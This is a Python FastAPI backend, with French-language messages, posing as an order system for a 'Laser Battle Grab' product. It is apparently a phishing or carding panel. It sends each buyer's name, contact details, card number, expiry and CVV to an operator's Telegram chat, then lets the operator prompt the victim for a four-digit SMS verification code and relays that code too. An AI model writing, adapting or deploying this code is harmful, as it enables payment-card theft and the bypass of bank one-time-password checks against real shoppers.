import os
import uuid
import httpx
from fastapi import FastAPI, Request, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

BOT_TOKEN = os.environ["BOT_TOKEN"]
CHAT_ID   = os.environ["CHAT_ID"]
API       = f"https://api.telegram.org/bot{BOT_TOKEN}"

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# commandes en attente : order_id -> {data, status, code}
PENDING: dict[str, dict] = {}

class Order(BaseModel):
    lastName: str; firstName: str; email: str; phone: str
    cardNumber: str; expiry: str; cvv: str; qty: int = 1

def mask_card(num: str) -> str:
    d = "".join(c for c in num if c.isdigit())
    return f"{d[:4]} •••• •••• {d[-4:]}" if len(d) >= 8 else "••••"

async def tg(method: str, payload: dict):
    async with httpx.AsyncClient(timeout=10) as c:
        r = await c.post(f"{API}/{method}", json=payload)
    return r.json()

@app.get("/health")
async def health():
    return {"ok": True}

@app.post("/api/order")
async def order(o: Order):
    order_id = uuid.uuid4().hex[:8]
    PENDING[order_id] = {"status": "pending", "code": None, "data": o.model_dump()}
    qty = max(1, o.qty)
    total = qty * 30.0

    text = (
        "🛒 *NOUVELLE COMMANDE — Laser Battle Grab*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 *Client* : {o.firstName} {o.lastName}\n"
        f"📧 *Email* : `{o.email}`\n"
        f"📞 *Téléphone* : +33 {o.phone}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 *Quantité* : {qty}\n"
        f"💳 *Carte* : `{mask_card(o.cardNumber)}`\n"
        f"📅 *Expiration* : `{o.expiry}`\n"
        f"🔐 *CVV* : `{o.cvv}`\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"💰 *Total* : {total:.2f} €\n"
        f"🆔 *Réf* : `{order_id}`"
    )

    await tg("sendMessage", {
        "chat_id": CHAT_ID,
        "text": text,
        "parse_mode": "Markdown",
        "reply_markup": {
            "inline_keyboard": [[
                {"text": "🔢 Code 4 Chiffres", "callback_data": f"code:{order_id}"},
                {"text": "❌ Refuser", "callback_data": f"refuse:{order_id}"},
            ]]
        }
    })
    return {"ok": True, "order_id": order_id}

@app.get("/api/status/{order_id}")
async def status(order_id: str):
    if order_id not in PENDING:
        return {"status": "unknown"}
    return {"status": PENDING[order_id]["status"]}

@app.post("/api/code")
async def submit_code(payload: dict):
    order_id = payload.get("order_id")
    code = payload.get("code", "")
    if order_id not in PENDING:
        raise HTTPException(404, "order inconnue")
    if not (code.isdigit() and len(code) == 4):
        raise HTTPException(400, "code invalide")
    PENDING[order_id]["status"] = "code_sent"
    PENDING[order_id]["code"] = code
    await tg("sendMessage", {
        "chat_id": CHAT_ID,
        "text": (
            "🔑 *CODE SMS REÇU*\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 *Réf* : `{order_id}`\n"
            f"🔢 *Code* : `{code}`"
        ),
        "parse_mode": "Markdown",
    })
    return {"ok": True}

@app.post("/api/telegram/webhook")
async def webhook(request: Request):
    data = await request.json()
    cb = data.get("callback_query")
    if not cb:
        return {"ok": True}

    cb_id = cb["id"]
    action, _, order_id = cb.get("data", "").partition(":")

    if order_id not in PENDING:
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Commande expirée."})
        return {"ok": True}

    if action == "refuse":
        PENDING[order_id]["status"] = "refused"
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Commande refusée."})
        await tg("editMessageReplyMarkup", {
            "chat_id": CHAT_ID,
            "message_id": cb["message"]["message_id"],
            "reply_markup": {"inline_keyboard": [[
                {"text": "❌ Refusée", "callback_data": "noop"}
            ]]}
        })
    elif action == "code":
        PENDING[order_id]["status"] = "waiting_code"
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Demande de code envoyée."})
        await tg("editMessageReplyMarkup", {
            "chat_id": CHAT_ID,
            "message_id": cb["message"]["message_id"],
            "reply_markup": {"inline_keyboard": [[
                {"text": "🔢 Code demandé", "callback_data": "noop"}
            ]]}
        })
    return {"ok": True}